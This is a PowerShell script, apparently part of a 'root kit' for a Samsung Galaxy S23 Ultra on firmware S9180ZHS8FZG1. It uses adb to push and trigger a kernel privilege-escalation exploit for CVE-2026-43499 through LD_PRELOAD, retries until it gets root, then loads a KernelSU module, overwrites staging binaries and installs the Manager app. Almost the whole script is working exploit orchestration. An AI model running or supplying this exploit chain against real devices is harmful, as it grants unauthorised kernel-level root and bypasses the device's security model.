# =============================================================================
#  s9180-root-kit dm3q (SM-S9180 / S9180ZHS8FZG1) - REAL KernelSU late-load
#
#  Default target is KernelSU v3.3.2 (32767, uapi_version 7). Pass
#  -KsuTarget 330 for backwards compatibility with v3.3.0 (32601).
#
#  Flow: exploit root -> helper --late-load -> helper execs
#    /data/local/tmp/ksud-selected (= target ksud) -> it stages
#    .ksud-stage onto /data/adb/ksud, loads its embedded REAL module
#    via ksuinit manual relocation, then runs features/sepolicy/su init.
#
#  Usage:
#    .\04-deploy-device.ps1                  full flow (default: v3.3.2)
#    .\04-deploy-device.ps1 -KsuTarget 330   full flow (v3.3.0 compat)
#    .\04-deploy-device.ps1 -Verify          check device state only
#    .\04-deploy-device.ps1 -SkipPush        files already on device
#    .\04-deploy-device.ps1 -NoApp           do not install the Manager
#    .\04-deploy-device.ps1 -Attempts 3      retry the exploit 3 times
#    .\04-deploy-device.ps1 -Serial <sn>     target a specific device
#    .\04-deploy-device.ps1 -InsModFallback  load module from file via insmod
#
#  Rollback: everything is memory-resident - REBOOT clears it. The original
#  App ksud-stage (md5 bd9080bc...) is backed up on device as
#  /data/local/tmp/.ksud-stage.orig before the first overwrite.
# =============================================================================

param(
    [ValidateSet("332","330")]
    [string]$KsuTarget = "332",
    [switch]$SkipPush,
    [switch]$NoApp,
    [switch]$Verify,
    [switch]$InsModFallback,
    [int]$Attempts = 1,
    [string]$Serial = ""   # set your device serial, or leave empty if only one device is attached
)

$ErrorActionPreference = "Continue"

# ===== config =====
$ScriptDir   = Split-Path -Parent $MyInvocation.MyCommand.Path
$Payload     = "$ScriptDir\payloads\dm3q-S9180ZHS8FZG1__payload"
$RootHelper  = "$ScriptDir\payloads\dm3q-S9180ZHS8FZG1__root"

# device paths (shared)
$DevPayload     = "/data/local/tmp/cve-2026-43499"
$DevRoot        = "/data/local/tmp/cve-2026-43499-root"
$DevSelected    = "/data/local/tmp/ksud-selected"   # helper --late-load execs THIS
$DevSelectedBak = "/data/local/tmp/ksud-selected.orig"
$DevStage       = "/data/local/tmp/.ksud-stage"     # stage_daemon_from source
$DevStageBak    = "/data/local/tmp/.ksud-stage.orig"

if ($KsuTarget -eq "332") {
    $KsuLabel        = "v3.3.2"
    $KsudBin         = "$ScriptDir\out-gha-332\ksud-332-dm3q\ksud-dm3q-S9180ZHS8FZG1-332-kdp"
    $KoBin           = "$ScriptDir\out-gha-332\kernelsu-332-dm3q-ko\android13-5.15_kernelsu-dm3q-S9180ZHS8FZG1-332.ko"
    $Apk             = "$ScriptDir\apk\KernelSU_v3.3.2_32767-release.apk"
    $DevKsud         = "/data/local/tmp/ksud-332"
    $DevKo           = "/data/local/tmp/kernelsu-dm3q-332.ko"
    $ExpectedVersion = "32767"
    $ExpectedUapi    = "7"
} else {
    $KsuLabel        = "v3.3.0"
    $KsudBin         = "$ScriptDir\out\ksud-dm3q-S9180ZHS8FZG1-330-kdp"
    $KoBin           = "$ScriptDir\out\android13-5.15_kernelsu-dm3q-S9180ZHS8FZG1-330.ko"
    $Apk             = "$ScriptDir\apk\KernelSU_v3.3.0_32601-release.apk"
    $DevKsud         = "/data/local/tmp/ksud-330"
    $DevKo           = "/data/local/tmp/kernelsu-dm3q-330.ko"
    $ExpectedVersion = "32601"
    $ExpectedUapi    = ""
}

$WarmupIters      = 400
$TargetFirmware   = "S9180ZHS8FZG1"
$SerialArgs       = if ($Serial -ne "") { @("-s", $Serial) } else { @() }

# ===== log =====
$LogDir = "$ScriptDir\logs"
if (-not (Test-Path $LogDir)) { New-Item -ItemType Directory -Path $LogDir -Force | Out-Null }
$TimeStamp = Get-Date -Format "yyyyMMdd_HHmmss"
$LogFile = "$LogDir\run_${KsuTarget}_$TimeStamp.log"

function Write-Log {
    param([string]$Level, [string]$Message)
    $line = "[$(Get-Date -Format 'HH:mm:ss')][$Level] $Message"
    Add-Content -Path $LogFile -Value $line
    switch ($Level) {
        "ERR"   { Write-Host $line -ForegroundColor Red }
        "WARN"  { Write-Host $line -ForegroundColor Yellow }
        "OK"    { Write-Host $line -ForegroundColor Green }
        "STAGE" { Write-Host $line -ForegroundColor Cyan }
        default { Write-Host $line }
    }
}

function Find-Adb {
    if ($env:ADB_BIN -and (Test-Path $env:ADB_BIN)) { return $env:ADB_BIN }
    foreach ($p in @("$env:USERPROFILE\platform-tools\adb.exe",
                     "$ScriptDir\adb-bin\adb.exe",
                     "$env:LOCALAPPDATA\Android\Sdk\platform-tools\adb.exe")) {
        if (Test-Path $p) { return $p }
    }
    return (Get-Command adb -ErrorAction SilentlyContinue).Source
}

function Invoke-Adb {
    param([string[]]$AdbArgs)
    $full = $SerialArgs + $AdbArgs
    Write-Log "ADB" ("& adb " + ($full -join ' '))
    $out = & $Adb @full 2>&1
    $rc = $LASTEXITCODE
    if ($rc -ne 0) { Write-Log "ERR" ("adb return=$rc :: " + ($full -join ' ')) }
    Add-Content -Path $LogFile -Value "[$(Get-Date -Format 'HH:mm:ss')][OUT] $out"
    return @{ Output = $out; ExitCode = $rc }
}

# ===== entry =====
Write-Host "============================================================" -ForegroundColor Cyan
Write-Host "  s9180-root-kit dm3q - REAL KernelSU $KsuLabel late-load" -ForegroundColor Cyan
Write-Host "  Galaxy S23 Ultra (SM-S9180 / $TargetFirmware)" -ForegroundColor Cyan
Write-Host "  target=$KsuTarget ($ExpectedVersion)  serial=$Serial  attempts=$Attempts  verify=$Verify" -ForegroundColor Cyan
Write-Host "  log: $LogFile" -ForegroundColor Cyan
Write-Host "============================================================" -ForegroundColor Cyan

$Adb = Find-Adb
if (-not $Adb) { Write-Log "ERR" "adb not found. Set `$env:ADB_BIN"; exit 1 }
Write-Log "OK" "adb: $Adb"

& $Adb start-server 2>&1 | Out-Null
$rawState = (& $Adb @SerialArgs get-state 2>&1 | Out-String)
$stateLine = ($rawState -split "\r?\n" | Where-Object { $_.Trim() -ne "" } | Select-Object -Last 1)
$state = if ($stateLine) { $stateLine.Trim() } else { "" }
if ($LASTEXITCODE -ne 0 -or $state -ne "device") {
    Write-Log "ERR" "device not connected (state=$state, serial=$Serial)"
    exit 1
}

$kernel = (& $Adb @SerialArgs shell "uname -r" | Out-String).Trim()
$fp = (& $Adb @SerialArgs shell "getprop ro.build.fingerprint" | Out-String).Trim()
Write-Log "INFO" "kernel=$kernel"
Write-Log "INFO" "fingerprint=$fp"
if ($fp -notmatch $TargetFirmware) {
    Write-Log "WARN" "firmware mismatch (expected $TargetFirmware)"
    $ans = Read-Host "continue anyway? (type YES)"
    if ($ans -ne "YES") { Write-Log "ERR" "cancelled by user"; exit 1 }
}

if ($Verify) {
    Write-Log "STAGE" "verify mode (target=$KsuTarget / $KsuLabel)"
    $mod = (& $Adb @SerialArgs shell "cat /proc/modules" 2>&1 | Out-String)
    if ($mod -match "kernelsu") { Write-Log "OK" "kernelsu loaded -> device has root" }
    else { Write-Log "WARN" "kernelsu not loaded -> not rooted since last reboot" }

    $ksudProbe = (& $Adb @SerialArgs shell "if [ -x $DevKsud ]; then echo $DevKsud; elif [ -x /data/adb/ksud ]; then echo /data/adb/ksud; fi" 2>&1 | Out-String)
    $ksudLine = ($ksudProbe -split "\r?\n" | Where-Object { $_.Trim() -ne "" } | Select-Object -Last 1)
    $ksudOnDev = if ($ksudLine) { $ksudLine.Trim() } else { "" }
    if ($ksudOnDev) {
        Write-Log "INFO" "using on-device ksud: $ksudOnDev"
        $info = (& $Adb @SerialArgs shell "$ksudOnDev debug info" 2>&1 | Out-String)
        Write-Host $info.Trim()
        if ($info -match "version:\s*$ExpectedVersion") {
            Write-Log "OK" "driver reports version: $ExpectedVersion ($KsuLabel)"
        } else {
            Write-Log "WARN" "driver does not report version: $ExpectedVersion"
        }
        if ($ExpectedUapi -ne "") {
            if ($info -match "uapi_version:\s*$ExpectedUapi") {
                Write-Log "OK" "driver reports uapi_version: $ExpectedUapi"
            } else {
                Write-Log "WARN" "driver does not report uapi_version: $ExpectedUapi"
            }
        }
    } else {
        Write-Log "WARN" "neither $DevKsud nor /data/adb/ksud found on device"
    }

    $suRaw = (& $Adb @SerialArgs shell "su -c id" 2>&1 | Out-String)
    $suLine = ($suRaw -split "\r?\n" | Where-Object { $_.Trim() -ne "" } | Select-Object -Last 1)
    $suId = if ($suLine) { $suLine.Trim() } else { "" }
    if ($suId -match "uid=0\(root\)") { Write-Log "OK" "su -c id -> $suId" }
    else { Write-Log "WARN" "su -c id failed or not root (output=$suId)" }

    Write-Log "OK" "verify done"
    exit 0
}

# ===== push =====
if (-not $SkipPush) {
    $requiredFiles = @($Payload, $RootHelper, $KsudBin, $KoBin)
    if (-not $NoApp) { $requiredFiles += $Apk }
    foreach ($f in $requiredFiles) {
        if (-not (Test-Path $f)) { Write-Log "ERR" "missing file: $f"; exit 1 }
    }
    Write-Log "STAGE" "push files ($KsuLabel)"
    Invoke-Adb @("push", $Payload, $DevPayload) | Out-Null
    Invoke-Adb @("push", $RootHelper, $DevRoot) | Out-Null
    Invoke-Adb @("push", $KsudBin, $DevKsud) | Out-Null
    Invoke-Adb @("push", $KoBin, $DevKo) | Out-Null
    Invoke-Adb @("shell", "if [ ! -f $DevSelectedBak ] && [ -f $DevSelected ]; then cp $DevSelected $DevSelectedBak; fi") | Out-Null
    Invoke-Adb @("shell", "if [ ! -f $DevStageBak ] && [ -f $DevStage ]; then cp $DevStage $DevStageBak; fi") | Out-Null
    Invoke-Adb @("shell", "cp $DevKsud $DevSelected; cp $DevKsud $DevStage; chmod 755 $DevPayload $DevRoot $DevKsud $DevSelected $DevStage $DevKo") | Out-Null
    Invoke-Adb @("shell", "md5sum $DevKsud $DevSelected $DevStage $DevKo $DevSelectedBak $DevStageBak") | Out-Null
    Write-Log "OK" "files pushed; ksud-selected and .ksud-stage now contain the $KsuLabel ksud"
}

# ===== warmup =====
Write-Log "STAGE" "warmup ($WarmupIters x /system/bin/true)"
$null = & $Adb @SerialArgs shell "i=0; while [ `$i -lt $WarmupIters ]; do /system/bin/true; i=`$((i+1)); done" 2>&1

# ===== exploit =====
Write-Log "STAGE" "trigger exploit (EXPLOIT_ATTEMPTS=$Attempts)"
Write-Host "device may reboot - this is expected" -ForegroundColor Yellow

$RootOk = $false
for ($attempt = 1; $attempt -le 3; $attempt++) {
    Write-Log "STAGE" "exploit attempt $attempt/3"
    $null = & $Adb @SerialArgs wait-for-device 2>&1
    Start-Sleep -Seconds 2
    $cmd = "CVE43499_ROOT_HELPER=$DevRoot EXPLOIT_ATTEMPTS=$Attempts LD_PRELOAD=$DevPayload /system/bin/true"
    $out = (& $Adb @SerialArgs shell $cmd 2>&1 | Out-String)
    Add-Content -Path $LogFile -Value "[$(Get-Date -Format 'HH:mm:ss')][OUT] $out"
    if ($out -match "temporary-root-ready") { $RootOk = $true; Write-Log "OK" "temporary-root-ready (attempt $attempt)"; break }
    $idOut = (& $Adb @SerialArgs exec-out $DevRoot "-c" "/system/bin/id" | Out-String)
    if ($idOut -match "uid=0\(root\)") { $RootOk = $true; Write-Log "OK" "uid=0(root) confirmed (attempt $attempt)"; break }
    if ($attempt -lt 3) { Write-Log "WARN" "attempt $attempt failed, retry in 3s"; Start-Sleep -Seconds 3 }
}
if (-not $RootOk) { Write-Log "ERR" "exploit did not yield root"; exit 1 }

# ===== late-load (real target ksud from .ksud-stage) =====
if (-not $InsModFallback) {
    Write-Log "STAGE" "late-load via $KsuLabel ksud (embedded module = real $KsuLabel code)"
    $ksuOut = Invoke-Adb @("shell", "$DevRoot --late-load")
} else {
    Write-Log "STAGE" "fallback: insmod the $KsuLabel module from file, then late-load"
    $ins = "$DevKsud insmod $DevKo"
    $insOut = (& $Adb @SerialArgs shell "$DevRoot -c '$ins'" 2>&1 | Out-String)
    Add-Content -Path $LogFile -Value "[$(Get-Date -Format 'HH:mm:ss')][OUT] insmod: $insOut"
    $ksuOut = Invoke-Adb @("shell", "$DevRoot --late-load")
}
Start-Sleep -Seconds 2

$modOut = (& $Adb @SerialArgs shell "cat /proc/modules" | Out-String)
if ($modOut -match "kernelsu") {
    Write-Log "OK" "kernelsu present in /proc/modules"
    $modOut -split "`n" | Where-Object { $_ -match "kernelsu" } | ForEach-Object { Write-Host $_.Trim() }
} else {
    Write-Log "ERR" "kernelsu missing from /proc/modules"
    Write-Host "check kmsg: adb shell su -c 'dmesg | tail -40'" -ForegroundColor Yellow
    exit 1
}

# ===== verify driver version =====
Write-Log "STAGE" "verify driver version"
$verOk = $false
$uapiOk = ($ExpectedUapi -eq "")
for ($i = 0; $i -lt 3; $i++) {
    $info = (& $Adb @SerialArgs shell "$DevKsud debug info" 2>&1 | Out-String)
    Add-Content -Path $LogFile -Value "[$(Get-Date -Format 'HH:mm:ss')][OUT] info: $info"
    foreach ($l in ($info -split "`n" | Where-Object { $_.Trim() -ne "" })) { Write-Log "INFO" "info> $($l.Trim())" }
    $verMatch = ($info -match "version:\s*$ExpectedVersion")
    $uapiMatch = ($ExpectedUapi -eq "") -or ($info -match "uapi_version:\s*$ExpectedUapi")
    if ($verMatch -and $uapiMatch) { $verOk = $true; $uapiOk = $true; break }
    Start-Sleep -Seconds 2
}
if ($verOk -and $uapiOk) {
    $uapiSuffix = if ($ExpectedUapi -ne "") { ", uapi_version: $ExpectedUapi" } else { "" }
    Write-Log "OK" "driver reports version $ExpectedVersion$uapiSuffix - real $KsuLabel module active"
} else {
    Write-Log "WARN" "driver does not match expected version $ExpectedVersion (uapi=$ExpectedUapi)"
}

# ===== Manager app =====
if (-not $NoApp) {
    Write-Log "STAGE" "install KernelSU Manager $KsuLabel ($ExpectedVersion)"
    $apkResult = Invoke-Adb @("install", "-r", $Apk)
    if ($apkResult.ExitCode -eq 0) {
        Write-Log "OK" "Manager installed (me.weishu.kernelsu)"
        $null = & $Adb @SerialArgs shell "am start -n me.weishu.kernelsu/.ui.MainActivity" 2>&1
    } else {
        Write-Log "WARN" "apk install failed, install manually: $Apk"
    }
}

Write-Host ""
Write-Host "============================================================" -ForegroundColor Cyan
Write-Host "  done." -ForegroundColor Green
Write-Host "  * root is memory-resident; reboot clears it" -ForegroundColor Gray
Write-Host "  * late-load ran REAL $KsuLabel code ($ExpectedVersion)" -ForegroundColor Gray
Write-Host "  * rollback: cp $DevSelectedBak $DevSelected ; cp $DevStageBak $DevStage ; reboot" -ForegroundColor Gray
Write-Host "  * log: $LogFile" -ForegroundColor Gray
Write-Host "============================================================" -ForegroundColor Cyan
